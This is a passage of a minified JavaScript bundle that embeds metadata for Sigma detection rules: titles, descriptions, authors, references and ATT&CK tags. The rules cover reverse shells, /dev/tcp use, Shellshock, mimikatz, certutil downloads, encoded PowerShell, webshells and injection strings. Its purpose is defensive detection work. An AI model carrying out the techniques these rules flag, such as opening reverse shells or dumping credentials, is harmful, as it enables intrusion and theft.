Systems)`,references:[`https://web.archive.org/web/20170319121015/http://www.threatgeek.com/2017/03/widespread-exploitation-attempts-using-cve-2017-5638.html`,`https://github.com/rapid7/metasploit-framework/blob/eb6535009f5fdafa954525687f09294918b5398d/modules/exploits/multi/http/struts_code_exec_exception_delegator.rb`,`http://pastebin.com/FtygZ1cg`,`https://artkond.com/2017/03/23/pivoting-guide/`],date:`2017-08-21`,modified:`2021-11-27`,tags:[`attack.execution`,`attack.t1059.004`],logsource:{product:`linux`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/lnx_shell_susp_log_entries.yml`,id:`f64b6e9a-5d9d-48a5-8289-e1dd2b3876e1`,name:null,title:`Suspicious Log Entries`,description:`Detects suspicious log entries in Linux log files`,status:`test`,level:`medium`,author:`Florian Roth (Nextron Systems)`,references:[`https://github.com/ossec/ossec-hids/blob/f6502012b7380208db81f82311ad4a1994d39905/etc/rules/syslog_rules.xml`],date:`2017-03-25`,modified:`2021-11-27`,tags:[`attack.impact`],logsource:{product:`linux`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/lnx_shell_susp_rev_shells.yml`,id:`738d9bcf-6999-4fdb-b4ac-3033037db8ab`,name:null,title:`Suspicious Reverse Shell Command Line`,description:`Detects suspicious shell commands or program code that may be executed or used in command line to establish a reverse shell`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems)`,references:[`https://alamot.github.io/reverse_shells/`],date:`2019-04-02`,modified:`2021-11-27`,tags:[`attack.execution`,`attack.t1059.004`],logsource:{product:`linux`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/lnx_shellshock.yml`,id:`c67e0c98-4d39-46ee-8f6b-437ebf6b950e`,name:null,title:`Shellshock Expression`,description:`Detects shellshock expressions in log files`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems)`,references:[`https://owasp.org/www-pdf-archive/Shellshock_-_Tudor_Enache.pdf`],date:`2017-03-14`,modified:`2022-10-09`,tags:[`attack.persistence`,`attack.t1505.003`],logsource:{product:`linux`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/lnx_susp_dev_tcp.yml`,id:`6cc5fceb-9a71-4c23-aeeb-963abe0b279c`,name:null,title:`Suspicious Use of /dev/tcp`,description:`Detects suspicious command with /dev/tcp`,status:`test`,level:`medium`,author:`frack113`,references:[`https://www.andreafortuna.org/2021/03/06/some-useful-tips-about-dev-tcp/`,`https://book.hacktricks.xyz/shells/shells/linux`,`https://github.com/redcanaryco/atomic-red-team/blob/f339e7da7d05f6057fdfcdd3742bfcf365fee2a9/atomics/T1046/T1046.md#atomic-test-1---port-scan`],date:`2021-12-10`,modified:`2023-01-06`,tags:[`attack.reconnaissance`],logsource:{product:`linux`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/lnx_susp_jexboss.yml`,id:`8ec2c8b4-557a-4121-b87c-5dfb3a602fae`,name:null,title:`JexBoss Command Sequence`,description:`Detects suspicious command sequence that JexBoss`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems)`,references:[`https://www.us-cert.gov/ncas/analysis-reports/AR18-312A`],date:`2017-08-24`,modified:`2025-11-22`,tags:[`attack.execution`,`attack.t1059.004`],logsource:{product:`linux`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/lnx_symlink_etc_passwd.yml`,id:`c67fc22a-0be5-4b4f-aad5-2b32c4b69523`,name:null,title:`Symlink Etc Passwd`,description:`Detects suspicious command lines that look as if they would create symbolic links to /etc/passwd`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems)`,references:[`https://www.qualys.com/2021/05/04/21nails/21nails.txt`],date:`2019-04-05`,modified:`2021-11-27`,tags:[`attack.t1204.001`,`attack.execution`],logsource:{product:`linux`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/sshd/lnx_sshd_susp_ssh.yml`,id:`e76b413a-83d0-4b94-8e4c-85db4a5b8bdc`,name:null,title:`Suspicious OpenSSH Daemon Error`,description:`Detects suspicious SSH / SSHD error messages that indicate a fatal or suspicious error that could be caused by exploiting attempts`,status:`test`,level:`medium`,author:`Florian Roth (Nextron Systems)`,references:[`https://github.com/openssh/openssh-portable/blob/c483a5c0fb8e8b8915fad85c5f6113386a4341ca/ssherr.c`,`https://github.com/ossec/ossec-hids/blob/1ecffb1b884607cb12e619f9ab3c04f530801083/etc/rules/sshd_rules.xml`],date:`2017-06-30`,modified:`2021-11-27`,tags:[`attack.initial-access`,`attack.t1190`],logsource:{product:`linux`,service:`sshd`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/syslog/lnx_syslog_security_tools_disabling_syslog.yml`,id:`49f5dfc1-f92e-4d34-96fa-feba3f6acf36`,name:null,title:`Disabling Security Tools - Builtin`,description:`Detects disabling security tools`,status:`test`,level:`medium`,author:`Ömer Günal, Alejandro Ortuno, oscd.community`,references:[`https://github.com/redcanaryco/atomic-red-team/blob/f339e7da7d05f6057fdfcdd3742bfcf365fee2a9/atomics/T1562.004/T1562.004.md`],date:`2020-06-17`,modified:`2022-11-26`,tags:[`attack.defense-impairment`,`attack.t1686`],logsource:{product:`linux`,service:`syslog`},falsepositives:[`Legitimate administration activities`]},{path:`rules/sigma/linux/builtin/syslog/lnx_syslog_susp_named.yml`,id:`c8e35e96-19ce-4f16-aeb6-fd5588dc5365`,name:null,title:`Suspicious Named Error`,description:`Detects suspicious DNS error messages that indicate a fatal or suspicious error that could be caused by exploiting attempts`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems)`,references:[`https://github.com/ossec/ossec-hids/blob/1ecffb1b884607cb12e619f9ab3c04f530801083/etc/rules/named_rules.xml`],date:`2018-02-20`,modified:`2022-10-05`,tags:[`attack.initial-access`,`attack.t1190`],logsource:{product:`linux`,service:`syslog`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/vsftpd/lnx_vsftpd_susp_error_messages.yml`,id:`377f33a1-4b36-4ee1-acee-1dbe4b43cfbe`,name:null,title:`Suspicious VSFTPD Error Messages`,description:`Detects suspicious VSFTPD error messages that indicate a fatal or suspicious error that could be caused by exploiting attempts`,status:`test`,level:`medium`,author:`Florian Roth (Nextron Systems)`,references:[`https://github.com/dagwieers/vsftpd/`],date:`2017-07-05`,modified:`2021-11-27`,tags:[`attack.initial-access`,`attack.t1190`],logsource:{product:`linux`,service:`vsftpd`},falsepositives:[`Unknown`]},{path:`rules/sigma/web/product/apache/web_apache_segfault.yml`,id:`1da8ce0b-855d-4004-8860-7d64d42063b1`,name:null,title:`Apache Worker Child Segmentation Fault`,description:`Detects an Apache worker process crashing with a segmentation fault. While this can
indicate a legitimate PHP or Apache module crash, it has also been observed as the only
visible artifact during exploitation of memory corruption vulnerabilities such as
CVE-2026-109618/9 (php2shell), where no corresponding PHP error log entry is written.`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems)`,references:[`https://jackalsyn.com/posts/php-up-2026.html`,`https://github.com/ikow/php2shell-poc`,`https://web.archive.org/web/20080513101652/http://www.securityfocus.com/infocus/1633`],date:`2017-02-28`,modified:`2026-12-19`,tags:[`attack.initial-access`,`attack.impact`,`attack.t1190`,`attack.t1499.004`,`cve.2026-109618`,`cve.2026-109619`],logsource:{service:`apache`},falsepositives:[`Legitimate PHP or Apache module crashes unrelated to exploitation (e.g. PHP extension bugs)`]},{path:`rules/sigma/web/product/apache/web_apache_threading_error.yml`,id:`e9a2b582-3f6a-48ac-b4a1-6849cdc50b3c`,name:null,title:`Apache Threading Error`,description:`Detects an issue in apache logs that reports threading related errors`,status:`test`,level:`medium`,author:`Florian Roth (Nextron Systems)`,references:[`https://github.com/hannob/apache-uaf/blob/da40f2be3684c8095ec6066fa68eb5c07a086233/README.md`],date:`2019-01-22`,modified:`2021-11-27`,tags:[`attack.initial-access`,`attack.lateral-movement`,`attack.t1190`,`attack.t1210`],logsource:{service:`apache`},falsepositives:[`3rd party apache modules - https://bz.apache.org/bugzilla/show_bug.cgi?id=46185`]},{path:`rules/sigma/web/product/nginx/web_nginx_core_dump.yml`,id:`59ec40bb-322e-40ab-808d-84fa690d7e56`,name:null,title:`Nginx Core Dump`,description:`Detects a core dump of a crashing Nginx worker process, which could be a signal of a serious problem or exploitation attempts.`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems)`,references:[`https://docs.nginx.com/nginx/admin-guide/monitoring/debugging/#enabling-core-dumps`,`https://www.x41-dsec.de/lab/advisories/x41-2021-002-nginx-resolver-copy/`],date:`2021-05-31`,modified:`2023-05-08`,tags:[`attack.impact`,`attack.t1499.004`],logsource:{service:`nginx`},falsepositives:[`Serious issues with a configuration or plugin`]},{path:`rules/sigma/web/webserver_generic/web_f5_tm_utility_bash_api_request.yml`,id:`85254a62-22be-4239-b79c-2ec17e566c37`,name:null,title:`F5 BIG-IP iControl Rest API Command Execution - Webserver`,description:`Detects POST requests to the F5 BIG-IP iControl Rest API "bash" endpoint, which allows the execution of commands on the BIG-IP`,status:`test`,level:`medium`,author:`Nasreddine Bencherchali (Nextron Systems), Thurein Oo`,references:[`https://f5-sdk.readthedocs.io/en/latest/apidoc/f5.bigip.tm.util.html#module-f5.bigip.tm.util.bash`,`https://community.f5.com/t5/technical-forum/icontrolrest-11-5-execute-bash-command/td-p/203029`,`https://community.f5.com/t5/technical-forum/running-bash-commands-via-rest-api/td-p/272516`],date:`2023-11-08`,modified:null,tags:[`attack.execution`,`attack.t1190`,`attack.initial-access`],logsource:{category:`webserver`},falsepositives:[`Legitimate usage of the BIG IP REST API to execute command for administration purposes`]},{path:`rules/sigma/web/webserver_generic/web_iis_tilt_shortname_scan.yml`,id:`7cb02516-6d95-4ffc-8eee-162075e111ac`,name:null,title:`Successful IIS Shortname Fuzzing Scan`,description:`When IIS uses an old .Net Framework it's possible to enumerate folders with the symbol "~"`,status:`test`,level:`medium`,author:`frack113`,references:[`https://github.com/projectdiscovery/nuclei-templates/blob/9d2889356eebba661c8407038e430759dfd4ec31/fuzzing/iis-shortname.yaml`,`https://www.exploit-db.com/exploits/19525`,`https://github.com/lijiejie/IIS_shortname_Scanner`],date:`2021-10-06`,modified:`2023-01-02`,tags:[`attack.initial-access`,`attack.t1190`],logsource:{category:`webserver`},falsepositives:[`Unknown`]},{path:`rules/sigma/web/webserver_generic/web_java_payload_in_access_logs.yml`,id:`583aa0a2-30b1-4d62-8bf3-ab73689efe6c`,name:null,title:`Java Payload Strings`,description:`Detects possible Java payloads in web access logs`,status:`test`,level:`high`,author:`frack113, Harjot Singh, "@cyb3rjy0t" (update)`,references:[`https://www.rapid7.com/blog/post/2022/06/02/active-exploitation-of-confluence-cve-2022-26134/`,`https://www.rapid7.com/blog/post/2021/09/02/active-exploitation-of-confluence-server-cve-2021-26084/`,`https://github.com/httpvoid/writeups/blob/62d3751945289d088ccfdf4d0ffbf61598a2cd7d/Confluence-RCE.md`,`https://twitter.com/httpvoid0x2f/status/1532924261035384832`,`https://medium.com/geekculture/text4shell-exploit-walkthrough-ebc02a01f035`],date:`2022-06-04`,modified:`2023-01-19`,tags:[`cve.2022-26134`,`cve.2021-26084`,`attack.initial-access`,`attack.t1190`],logsource:{category:`webserver`},falsepositives:[`Legitimate apps`]},{path:`rules/sigma/web/webserver_generic/web_jndi_exploit.yml`,id:`412d55bc-7737-4d25-9542-5b396867ce55`,name:null,title:`JNDIExploit Pattern`,description:`Detects exploitation attempt using the JNDI-Exploit-Kit`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems)`,references:[`https://github.com/pimps/JNDI-Exploit-Kit`,`https://web.archive.org/web/20231015205935/https://githubmemory.com/repo/FunctFan/JNDIExploit`],date:`2021-12-12`,modified:`2022-12-25`,tags:[`attack.initial-access`,`attack.t1190`],logsource:{category:`webserver`},falsepositives:[`Legitimate apps the use these paths`]},{path:`rules/sigma/web/webserver_generic/web_path_traversal_exploitation_attempt.yml`,id:`7745c2ea-24a5-4290-b680-04359cb84b35`,name:null,title:`Path Traversal Exploitation Attempts`,description:`Detects path traversal exploitation attempts`,status:`test`,level:`medium`,author:`Subhash Popuri (@pbssubhash), Florian Roth (Nextron Systems), Thurein Oo, Nasreddine Bencherchali (Nextron Systems)`,references:[`https://github.com/projectdiscovery/nuclei-templates`,`https://book.hacktricks.xyz/pentesting-web/file-inclusion`],date:`2021-09-25`,modified:`2023-08-31`,tags:[`attack.initial-access`,`attack.t1190`],logsource:{category:`webserver`},falsepositives:[`Expected to be continuously seen on systems exposed to the Internet`,`Internal vulnerability scanners`]},{path:`rules/sigma/web/webserver_generic/web_source_code_enumeration.yml`,id:`953d460b-f810-420a-97a2-cfca4c98e602`,name:null,title:`Source Code Enumeration Detection by Keyword`,description:`Detects source code enumeration that use GET requests by keyword searches in URL strings`,status:`test`,level:`medium`,author:`James Ahearn`,references:[`https://pentester.land/tutorials/2018/10/25/source-code-disclosure-via-exposed-git-folder.html`,`https://medium.com/@logicbomb_1/bugbounty-how-i-was-able-to-download-the-source-code-of-indias-largest-telecom-service-52cf5c5640a1`],date:`2019-06-08`,modified:`2022-10-05`,tags:[`attack.discovery`,`attack.t1083`],logsource:{category:`webserver`},falsepositives:[`Unknown`]},{path:`rules/sigma/web/webserver_generic/web_sql_injection_in_access_logs.yml`,id:`5513deaf-f49a-46c2-a6c8-3f111b5cb453`,name:null,title:`SQL Injection Strings In URI`,description:`Detects potential SQL injection attempts via GET requests in access logs.`,status:`test`,level:`high`,author:`Saw Win Naung, Nasreddine Bencherchali (Nextron Systems), Thurein Oo (Yoma Bank)`,references:[`https://www.acunetix.com/blog/articles/exploiting-sql-injection-example/`,`https://www.acunetix.com/blog/articles/using-logs-to-investigate-a-web-application-attack/`,`https://brightsec.com/blog/sql-injection-payloads/`,`https://web.archive.org/web/20251214222520/https://github.com/payloadbox/sql-injection-payload-list`,`https://book.hacktricks.xyz/pentesting-web/sql-injection/mysql-injection`],date:`2020-02-22`,modified:`2026-12-07`,tags:[`attack.initial-access`,`attack.t1190`],logsource:{category:`webserver`},falsepositives:[`Java scripts and CSS Files`,`User searches in search boxes of the respective website`,`Internal vulnerability scanners can cause some serious FPs when used, if you experience a lot of FPs due to this think of adding more filters such as "User Agent" strings and more response codes`]},{path:`rules/sigma/web/webserver_generic/web_ssti_in_access_logs.yml`,id:`ada3bc4f-f0fd-42b9-ba91-e105e8af7342`,name:null,title:`Server Side Template Injection Strings`,description:`Detects SSTI attempts sent via GET requests in access logs`,status:`test`,level:`high`,author:`Nasreddine Bencherchali (Nextron Systems)`,references:[`https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection`,`https://web.archive.org/web/20251112054341/https://github.com/payloadbox/ssti-payloads`],date:`2022-06-14`,modified:null,tags:[`attack.stealth`,`attack.t1221`],logsource:{category:`webserver`},falsepositives:[`User searches in search boxes of the respective website`,`Internal vulnerability scanners can cause some serious FPs when used, if you experience a lot of FPs due to this think of adding more filters such as "User Agent" strings and more response codes`]},{path:`rules/sigma/web/webserver_generic/web_susp_useragents.yml`,id:`19aa4f58-94ca-45ff-bc34-92e533c0994a`,name:null,title:`Suspicious User-Agents Related To Recon Tools`,description:`Detects known suspicious (default) user-agents related to scanning/recon tools`,status:`test`,level:`medium`,author:`Nasreddine Bencherchali (Nextron Systems), Tim Shelton`,references:[`https://github.com/commixproject/commix/blob/c7f1447371524427bb30abe731235acc7386153b/src/utils/settings.py#L281`,`https://github.com/epi052/feroxbuster/blob/ffdf871abe0a358a1531ba4135e208d4dbe8fc31/src/config/utils.rs#L100`,`https://github.com/ffuf/ffuf/blob/ce3cf6bd733a24d3a9f024305234c1a6298198eb/pkg/runner/simple.go#L130`,`https://github.com/lanmaster53/recon-ng/blob/9e907dfe09fce2997f0301d746796408e01a60b7/recon/core/base.py#L92`,`https://github.com/nmap/nmap/blob/2e47fa87469fd358ef64689d2d2de7294e385eb8/nselib/http.lua#L160`,`https://github.com/OJ/gobuster/blob/d20300cc46096984565e82fb73a45bf8d281b990/libgobuster/helpers.go#L124`,`https://github.com/sqlmapproject/sqlmap/blob/be216041e2f255ae43b050d466bd5bf92681e665/lib/core/settings.py#L29`,`https://github.com/sullo/nikto/blob/999670cb6a939b6c93840ce666941756e4c5dcf5/program/plugins/nikto_core.plugin#L3515`,`https://github.com/urbanadventurer/WhatWeb/blob/d279d93042d034f3fd29d5a893d44ccc0595d3f8/lib/whatweb.rb#L68`,`https://github.com/wpscanteam/wpscan/blob/4f1ce142b9768044be3e35bd0cddf1052e35efe8/lib/wpscan/browser.rb#L32`,`https://github.com/xmendez/wfuzz/blob/2263cd0932fef333118cd197656f709141bab615/src/wfuzz/facade.py#L43`,`https://github.com/zmap/zgrab2/blob/e91fc9860ca6611eb7c6fe7d2fe2be70212a37ba/modules/http/scanner.go#L54`],date:`2022-07-19`,modified:`2026-06-11`,tags:[`attack.initial-access`,`attack.t1190`],logsource:{category:`webserver`},falsepositives:[`Unknown`]},{path:`rules/sigma/web/webserver_generic/web_susp_windows_path_uri.yml`,id:`9f6a34b4-2688-4eb7-a7f5-e39fef573d0e`,name:null,title:`Suspicious Windows Strings In URI`,description:`Detects suspicious Windows strings in URI which could indicate possible exfiltration or webshell communication`,status:`test`,level:`high`,author:`Nasreddine Bencherchali (Nextron Systems)`,references:[`https://thedfirreport.com/2022/06/06/will-the-real-msiexec-please-stand-up-exploit-leads-to-data-exfiltration/`],date:`2022-06-06`,modified:`2023-01-02`,tags:[`attack.persistence`,`attack.exfiltration`,`attack.t1505.003`],logsource:{category:`webserver`},falsepositives:[`Legitimate application and websites that use windows paths in their URL`]},{path:`rules/sigma/web/webserver_generic/web_webshell_regeorg.yml`,id:`2ea44a60-cfda-11ea-87d0-0242ac130003`,name:null,title:`Webshell ReGeorg Detection Via Web Logs`,description:`Certain strings in the uri_query field when combined with null referer and null user agent can indicate activity associated with the webshell ReGeorg.`,status:`test`,level:`high`,author:`Cian Heasley`,references:[`https://community.rsa.com/community/products/netwitness/blog/2019/02/19/web-shells-and-netwitness-part-3`,`https://github.com/sensepost/reGeorg`],date:`2020-08-04`,modified:`2023-01-02`,tags:[`attack.persistence`,`attack.t1505.003`],logsource:{category:`webserver`},falsepositives:[`Web applications that use the same URL parameters as ReGeorg`]},{path:`rules/sigma/web/webserver_generic/web_win_webshells_in_access_logs.yml`,id:`7ff9db12-1b94-4a79-ba68-a2402c5d6729`,name:null,title:`Windows Webshell Strings`,description:`Detects common commands used in Windows webshells`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems), Nasreddine Bencherchali (Nextron Systems)`,references:[`https://web.archive.org/web/20240616122526/https://bad-jubies.github.io/RCE-NOW-WHAT/`,`https://m365internals.com/2022/10/07/hunting-in-on-premises-exchange-server-logs/`],date:`2017-02-19`,modified:`2022-11-18`,tags:[`attack.persistence`,`attack.t1505.003`],logsource:{category:`webserver`},falsepositives:[`Web sites like wikis with articles on os commands and pages that include the os commands in the URLs`,`User searches in search boxes of the respective website`]},{path:`rules/sigma/web/webserver_generic/web_xss_in_access_logs.yml`,id:`65354b83-a2ea-4ea6-8414-3ab38be0d409`,name:null,title:`Cross Site Scripting Strings`,description:`Detects XSS attempts injected via GET requests in access logs`,status:`test`,level:`high`,author:`Saw Win Naung, Nasreddine Bencherchali`,references:[`https://web.archive.org/web/20251215224505/https://github.com/payloadbox/xss-payload-list`,`https://portswigger.net/web-security/cross-site-scripting/contexts`],date:`2021-08-15`,modified:`2022-06-14`,tags:[`attack.initial-access`,`attack.t1189`],logsource:{category:`webserver`},falsepositives:[`JavaScripts,CSS Files and PNG files`,`User searches in search boxes of the respective website`,`Internal vulnerability scanners can cause some serious FPs when used, if you experience a lot of FPs due to this think of adding more filters such as "User Agent" strings and more response codes`]},{path:`rules/sigma/windows/process_creation/proc_creation_win_certutil_download.yml`,id:`19b08b1c-861d-4e75-a1ef-ea0c1baf202b`,name:null,title:`Suspicious Download Via Certutil.EXE`,description:`Detects the execution of certutil with certain flags that allow the utility to download files.`,status:`test`,level:`medium`,author:`Florian Roth (Nextron Systems), Jonhnathan Ribeiro, oscd.community, Nasreddine Bencherchali (Nextron Systems)`,references:[`https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil`,`https://forensicitguy.github.io/agenttesla-vba-certutil-download/`,`https://news.sophos.com/en-us/2021/04/13/compromised-exchange-server-hosting-cryptojacker-targeting-other-exchange-servers/`,`https://twitter.com/egre55/status/1087685529016193025`,`https://lolbas-project.github.io/lolbas/Binaries/Certutil/`,`https://www.hexacorn.com/blog/2020/08/23/certutil-one-more-gui-lolbin`],date:`2023-02-15`,modified:`2025-12-01`,tags:[`attack.stealth`,`attack.t1027`,`attack.command-and-control`,`attack.t1105`],logsource:{product:`windows`,category:`process_creation`},falsepositives:[`Unknown`]},{path:`rules/sigma/windows/process_creation/proc_creation_win_conhost_legacy_option.yml`,id:`3037d961-21e9-4732-b27a-637bcc7bf539`,name:null,title:`Suspicious High IntegrityLevel Conhost Legacy Option`,description:`ForceV1 asks for information directly from the kernel space. Conhost connects to the console application. High IntegrityLevel means the process is running with elevated privileges, such as an Administrator context.`,status:`test`,level:`informational`,author:`frack113`,references:[`https://cybercryptosec.medium.com/covid-19-cyber-infection-c615ead7c29`,`https://thedfirreport.com/2022/04/04/stolen-images-campaign-ends-in-conti-ransomware/`,`https://learn.microsoft.com/en-us/windows/win32/secauthz/mandatory-integrity-control`],date:`2022-12-09`,modified:`2024-12-01`,tags:[`attack.stealth`,`attack.t1202`],logsource:{product:`windows`,category:`process_creation`},falsepositives:[`Very Likely, including launching cmd.exe via Run As Administrator`]},{path:`rules/sigma/windows/process_creation/proc_creation_win_hktl_mimikatz_command_line.yml`,id:`a642964e-bead-4bed-8910-1bb4d63e3b4d`,name:null,title:`HackTool - Mimikatz Execution`,description:`Detection well-known mimikatz command line arguments`,status:`test`,level:`high`,author:`Teymur Kheirkhabarov, oscd.community, David ANDRE (additional keywords), Tim Shelton`,references:[`https://www.slideshare.net/heirhabarov/hunting-for-credentials-dumping-in-windows-environment`,`https://tools.thehacker.recipes/mimikatz/modules`],date:`2019-10-22`,modified:`2023-02-21`,tags:[`attack.credential-access`,`attack.t1003.001`,`attack.t1003.002`,`attack.t1003.004`,`attack.t1003.005`,`attack.t1003.006`],logsource:{product:`windows`,category:`process_creation`},falsepositives:[`Unlikely`]},{path:`rules/sigma/windows/process_creation/proc_creation_win_mshta_susp_execution.yml`,id:`cc7abbd0-762b-41e3-8a26-57ad50d2eea3`,name:null,title:`MSHTA Execution with Suspicious File Extensions`,description:`Detects execution of mshta.exe with file types that looks like they do not typically represent HTA (HTML Application) content,
such as .png, .jpg, .zip, .pdf, and others, which are often polyglots. MSHTA is a legitimate Windows utility for executing HTML Applications
containing VBScript or JScript. Threat actors often abuse this lolbin utility to download and
execute malicious scripts disguised as benign files or hosted under misleading extensions to evade detection.
`,status:`test`,level:`high`,author:`Diego Perez (@darkquassar), Markus Neis, Swisscom (Improve Rule), Swachchhanda Shrawan Poudel (Nextron Systems)`,references:[`http://blog.sevagas.com/?Hacking-around-HTA-files`,`https://0x00sec.org/t/clientside-exploitation-in-2018-how-pentesting-has-changed/7356`,`https://learn.microsoft.com/en-us/previous-versions/dotnet/framework/data/xml/xslt/xslt-stylesheet-scripting-using-msxsl-script`,`https://medium.com/tsscyber/pentesting-and-hta-bypassing-powershell-constrained-language-mode-53a42856c997`,`https://web.archive.org/web/20220815000641/https://twitter.com/mattifestation/status/1326228491302563846`,`https://www.virustotal.com/gui/file/c1f27d9795a2eba630db8a043580a0761798f06370fb1317067805f8a845b00c`],date:`2019-02-22`,modified:`2025-05-12`,tags:[`attack.stealth`,`attack.t1140`,`attack.t1218.005`,`attack.execution`,`attack.t1059.007`,`cve.2020-1599`],logsource:{product:`windows`,category:`process_creation`},falsepositives:[`False positives depend on scripts and administrative tools used in the monitored environment`]},{path:`rules/sigma/windows/process_creation/proc_creation_win_net_user_add.yml`,id:`cd219ff3-fa99-45d4-8380-a7d15116c6dc`,name:null,title:`New User Created Via Net.EXE`,description:`Identifies the creation of local users via the net.exe command.`,status:`test`,level:`medium`,author:`Endgame, JHasenbusch (adapted to Sigma for oscd.community)`,references:[`https://eqllib.readthedocs.io/en/latest/analytics/014c3f51-89c6-40f1-ac9c-5688f26090ab.html`,`https://github.com/redcanaryco/atomic-red-team/blob/f339e7da7d05f6057fdfcdd3742bfcf365fee2a9/atomics/T1136.001/T1136.001.md`],date:`2018-10-30`,modified:`2023-02-21`,tags:[`attack.persistence`,`attack.t1136.001`],logsource:{product:`windows`,category:`process_creation`},falsepositives:[`Legitimate user creation.`,`Better use event IDs for user creation rather than command line rules.`]},{path:`rules/sigma/windows/process_creation/proc_creation_win_office_spawn_exe_from_users_directory.yml`,id:`aa3a6f94-890e-4e22-b634-ffdfd54792cc`,name:null,title:`Suspicious Binary In User Directory Spawned From Office Application`,description:`Detects an executable in the users directory started from one of the Microsoft Office suite applications (Word, Excel, PowerPoint, Publisher, Visio)`,status:`test`,level:`high`,author:`Jason Lynch`,references:[`https://blog.morphisec.com/fin7-not-finished-morphisec-spots-new-campaign`,`https://www.virustotal.com/gui/file/23160972c6ae07f740800fa28e421a81d7c0ca5d5cab95bc082b4a986fbac57`],date:`2019-04-02`,modified:`2023-02-04`,tags:[`attack.execution`,`attack.t1204.002`,`attack.g0046`,`car.2013-05-002`],logsource:{product:`windows`,category:`process_creation`},falsepositives:[`Unknown`]},{path:`rules/sigma/windows/process_creation/proc_creation_win_powershell_base64_encoded_cmd.yml`,id:`ca2092a1-c273-4878-9b4b-0d60115bf5ea`,name:null,title:`Suspicious Encoded PowerShell Command Line`,description:`Detects suspicious powershell process starts with base64 encoded commands (e.g. Emotet)`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems), Markus Neis, Jonhnathan Ribeiro, Daniil Yugoslavskiy, Anton Kutepov, oscd.community`,references:[`https://app.any.run/tasks/6217d77d-3189-4db2-a957-8ab239f3e01e`],date:`2018-09-03`,modified:`2023-04-06`,tags:[`attack.execution`,`attack.t1059.001`],logsource:{product:`windows`,category:`process_creation`},falsepositives:[]},{path:`rules/sigma/windows/process_creation/proc_creation_win_regsvr32_susp_parent.yml`,id:`ab37a6ec-6068-432b-a64e-2c7bf95b1d22`,name:null,title:`Scripting/CommandLine Process Spawned Regsvr32`,description:`Detects various command line and scripting engines/processes such as "PowerShell", "Wscript", "Cmd", etc. spawning a "regsvr32" instance.`,status:`test`,level:`medium`,author:`Florian Roth (Nextron Systems), Nasreddine Bencherchali (Nextron Systems)`,references:[`https://web.archive.org/web/20171001085340/https://subt0x10.blogspot.com/2017/04/bypass-application-whitelisting-script.html`,`https://app.any.run/tasks/34221348-072d-4b70-93f3-aa71f6ebecad/`],date:`2023-05-26`,modified:null,tags:[`attack.stealth`,`attack.t1218.010`],logsource:{product:`windows`,category:`process_creation`},falsepositives:[`Legitimate ".bat", ".hta", ".ps1" or ".vbs" scripts leverage legitimately often. Apply additional filter and exclusions as necessary`,`Some legitimate Windows services`]},{path:`rules/sigma/windows/process_creation/proc_creation_win_rundll32_susp_activity.yml`,id:`e593cf51-88db-4ee1-b920-37e89012a3c9`,name:null,title:`Potentially Suspicious Rundll32 Activity`,description:`Detects suspicious execution of rundll32, with specific calls to some DLLs with known LOLBIN functionalities`,status:`test`,level:`medium`,author:`juju4, Jonhnathan Ribeiro, oscd.community, Nasreddine Bencherchali (Nextron Systems)`,references:[`http://www.hexacorn.com/blog/2017/05/01/running-programs-via-proxy-jumping-on-a-edr-bypass-trampoline/`,`https://twitter.com/Hexacorn/status/885258886428725250`,`https://gist.github.com/ryhanson/227229866af52e2d963cf941af135a52`,`https://twitter.com/nas_bench/status/1433344116071583746`,`https://twitter.com/eral4m/status/1479106975967240209`,`https://twitter.com/eral4m/status/1479080793003671557`],date:`2019-01-16`,modified:`2023-05-17`,tags:[`attack.stealth`,`attack.t1218.011`],logsource:{product:`windows`,category:`process_creation`},falsepositives:[`False positives depend on scripts and administrative tools used in the monitored environment`]}],lr=`7e5653f48a85fd2e12f79f2ead7451776e49dce0`,ur=6e4,dr=60*ur,fr=`db-02`,pr=3120,mr=Object.assign({"../../../../../rules/sigma/linux/builtin/clamav/lnx_clamav_relevant_message.yml":Mt,"../../../../../rules/sigma/linux/builtin/cron/lnx_cron_crontab_file_modification.yml":Nt,"../../../../../rules/sigma/linux/builtin/guacamole/lnx_guacamole_susp_guacamole.yml":Pt,"../../../../../rules/sigma/linux/builtin/lnx_apt_equationgroup_lnx.yml":Ft,"../../../../../rules/sigma/linux/builtin/lnx_buffer_overflows.yml":It,"../../../../../rules/sigma/linux/builtin/lnx_clear_syslog.yml":Lt,"../../../../../rules/sigma/linux/builtin/lnx_file_copy.yml":Rt,"../../../../../rules/sigma/linux/builtin/lnx_ldso_preload_injection.yml":zt,"../../../../../rules/sigma/linux/builtin/lnx_potential_susp_ebpf_activity.yml":Bt,"../../../../../rules/sigma/linux/builtin/lnx_privileged_user_creation.yml":Vt,"../../../../../rules/sigma/linux/builtin/lnx_shell_clear_cmd_history.yml":Ht,"../../../../../rules/sigma/linux/builtin/lnx_shell_susp_commands.yml":Ut,"../../../../../rules/sigma/linux/builtin/lnx_shell_susp_log_entries.yml":Wt,"../../../../../rules/sigma/linux/builtin/lnx_shell_susp_rev_shells.yml":Gt,"../../../../../rules/sigma/linux/builtin/lnx_shellshock.yml":Kt,"../../../../../rules/sigma/linux/builtin/lnx_susp_dev_tcp.yml":qt,"../../../../../rules/sigma/linux/builtin/lnx_susp_jexboss.yml":Jt,"../../../../../rules/sigma/linux/builtin/lnx_symlink_etc_passwd.yml":Yt,"../../../../../rules/sigma/linux/builtin/sshd/lnx_sshd_susp_ssh.yml":Xt,"../../../../../rules/sigma/linux/builtin/syslog/lnx_syslog_